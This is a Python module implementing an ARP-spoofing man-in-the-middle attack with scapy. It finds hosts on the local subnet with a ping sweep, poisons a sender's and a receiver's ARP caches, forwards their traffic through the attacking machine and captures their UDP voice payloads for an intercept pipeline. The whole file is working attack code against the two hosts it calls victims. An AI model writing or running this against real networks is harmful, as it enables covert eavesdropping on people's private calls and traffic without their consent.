"""ARP-spoofing interception for the MITM.

On a switched network that forwards unicast but drops broadcast (many phone hotspots),
the passive broadcast sniff sees nothing: the sender's voice is unicast to the receiver
and never reaches the MITM. This module puts the MITM in the path - it poisons the
sender's and receiver's ARP caches so their traffic flows through this machine, captures
the UDP voice for the intercept pipeline, and forwards every frame on so the two stay
connected (key exchange and internet keep working).

Runtime needs: npcap installed, and the MITM run as ADMINISTRATOR. scapy is imported
lazily inside the methods, so the rest of the app runs (broadcast mode) with neither
scapy nor npcap present.

shortcut: the live poison/sniff is not unit-tested (it needs real NICs + npcap); the
capture->intercept glue (BroadcastListener.inject) is tested instead. Upgrade to a
packet-level integration test if this grows. Also: a managed AP with Dynamic ARP
Inspection will drop the forged replies, and this then silently captures nothing.
"""
from __future__ import annotations

import re
import threading
import time


class ArpSpoofer:
    REPOISON_SECONDS = 1.5

    def __init__(self, sender_ip: str, receiver_ip: str, port: int, on_payload,
                 log=None, iface: str | None = None):
        self.sender_ip = sender_ip
        self.receiver_ip = receiver_ip
        self.port = int(port)
        self.on_payload = on_payload          # on_payload(data: bytes, src) per captured datagram
        self.log = log or (lambda m, level="info": print(f"[ARP] {m}"))
        self.iface = iface
        self._running = False
        self._sniffer = None
        self._l2 = None                      # one reused L2 send socket (fast forwarding)
        self._my_mac = self._sender_mac = self._receiver_mac = None

    def start(self) -> None:
        from scapy.all import AsyncSniffer, conf, get_if_hwaddr, getmacbyip
        self._my_mac = get_if_hwaddr(self.iface or conf.iface)
        self._sender_mac = getmacbyip(self.sender_ip)
        self._receiver_mac = getmacbyip(self.receiver_ip)
        if not self._sender_mac or not self._receiver_mac:
            raise RuntimeError(
                f"Could not resolve MAC addresses (sender={self._sender_mac}, "
                f"receiver={self._receiver_mac}). Are both devices online on this subnet?")
        # Capture only the redirected traffic between the two victims that now lands on MY
        # MAC. Forward ALL of it (so key exchange and internet keep working) and intercept
        # the voice (UDP <port>).
        bpf = (f"ether dst {self._my_mac} and ip and "
               f"((src host {self.sender_ip} and dst host {self.receiver_ip}) or "
               f"(src host {self.receiver_ip} and dst host {self.sender_ip}))")
        self._running = True
        # One reused L2 socket for forwarding: opening a socket per packet (sendp) is too slow
        # and drops a 60 s (~700-packet) voice burst, so a long message never reassembles.
        self._l2 = conf.L2socket(iface=self.iface)
        self._sniffer = AsyncSniffer(filter=bpf, prn=self._forward, store=False, iface=self.iface)
        self._sniffer.start()
        threading.Thread(target=self._poison_loop, daemon=True).start()
        self.log(f"ARP-spoofing on: {self.sender_ip} <-> {self.receiver_ip} now flow through me; "
                 f"capturing UDP {self.port}. (npcap + admin required.)", "bad")

    def _poison_loop(self) -> None:
        from scapy.all import ARP, send
        while self._running:
            # op=2 (reply): tell each victim that the OTHER's IP is at MY MAC.
            send(ARP(op=2, pdst=self.sender_ip, hwdst=self._sender_mac,
                     psrc=self.receiver_ip, hwsrc=self._my_mac), verbose=False)
            send(ARP(op=2, pdst=self.receiver_ip, hwdst=self._receiver_mac,
                     psrc=self.sender_ip, hwsrc=self._my_mac), verbose=False)
            time.sleep(self.REPOISON_SECONDS)

    def _forward(self, pkt) -> None:
        from scapy.all import IP, UDP, Ether
        dst_ip = pkt[IP].dst
        real_mac = (self._receiver_mac if dst_ip == self.receiver_ip
                    else self._sender_mac if dst_ip == self.sender_ip else None)
        if real_mac is None:
            return
        if pkt.haslayer(UDP) and self.port in (pkt[UDP].dport, pkt[UDP].sport):
            payload = bytes(pkt[UDP].payload)
            if payload:
                try:
                    self.on_payload(payload, (pkt[IP].src, pkt[UDP].sport))
                except Exception as exc:
                    self.log(f"intercept error: {exc}", "warn")
        pkt[Ether].src = self._my_mac
        pkt[Ether].dst = real_mac
        try:
            self._l2.send(pkt)
        except Exception:
            pass

    def stop(self) -> None:
        self._running = False
        if self._sniffer is not None:
            try:
                self._sniffer.stop()
            except Exception:
                pass
            self._sniffer = None
        if self._l2 is not None:
            try:
                self._l2.close()
            except Exception:
                pass
            self._l2 = None
        self._restore()
        self.log("ARP-spoofing stopped; victim ARP caches restored.", "info")

    def _restore(self) -> None:
        from scapy.all import ARP, send
        if not (self._sender_mac and self._receiver_mac):
            return
        for _ in range(3):      # re-assert the correct mappings so the network heals fast
            send(ARP(op=2, pdst=self.sender_ip, hwdst=self._sender_mac,
                     psrc=self.receiver_ip, hwsrc=self._receiver_mac), verbose=False)
            send(ARP(op=2, pdst=self.receiver_ip, hwdst=self._receiver_mac,
                     psrc=self.sender_ip, hwsrc=self._sender_mac), verbose=False)
            time.sleep(0.2)


def _dynamic_entries(arp_output: str, exclude: set) -> list[tuple[str, str]]:
    """Parse `arp -a` output into sorted [(ip, mac)] of dynamic entries, minus `exclude`."""
    hosts, seen = [], set()
    for ip, mac in re.findall(r"(\d+\.\d+\.\d+\.\d+)\s+([0-9A-Fa-f-]{17})\s+dynamic", arp_output):
        if ip not in seen and ip not in exclude:
            seen.add(ip)
            hosts.append((ip, mac))
    return sorted(hosts)


def sweep_hosts(timeout: float = 1.2) -> list[tuple[str, str]]:
    """List live hosts (ip, mac) on the MITM's /24(s) so the user can pick the sender and
    receiver. Uses a UNICAST ping sweep + the OS ARP table, NOT scapy's ARP broadcast sweep:
    a hotspot that drops bulk broadcast also drops a 254-wide ARP burst (so arping finds
    nothing), but it forwards unicast ICMP, which the sweep uses to populate the ARP table.
    No npcap/admin needed for this (unlike the spoofing itself)."""
    import concurrent.futures
    import subprocess
    import net
    CREATE_NO_WINDOW = 0x08000000
    mine = set(net.all_ipv4()) | {"127.0.0.1"}
    targets = set()
    for ip in net.all_ipv4():
        if ip.count(".") == 3 and not ip.startswith("127."):
            prefix = ip.rsplit(".", 1)[0]
            targets.update(f"{prefix}.{h}" for h in range(1, 255))

    def _ping(ip):
        subprocess.run(["ping", "-n", "1", "-w", str(int(timeout * 1000)), ip],
                       capture_output=True, creationflags=CREATE_NO_WINDOW)

    with concurrent.futures.ThreadPoolExecutor(max_workers=96) as ex:
        list(ex.map(_ping, targets))
    out = subprocess.run(["arp", "-a"], capture_output=True, text=True,
                         creationflags=CREATE_NO_WINDOW).stdout
    return _dynamic_entries(out, mine)
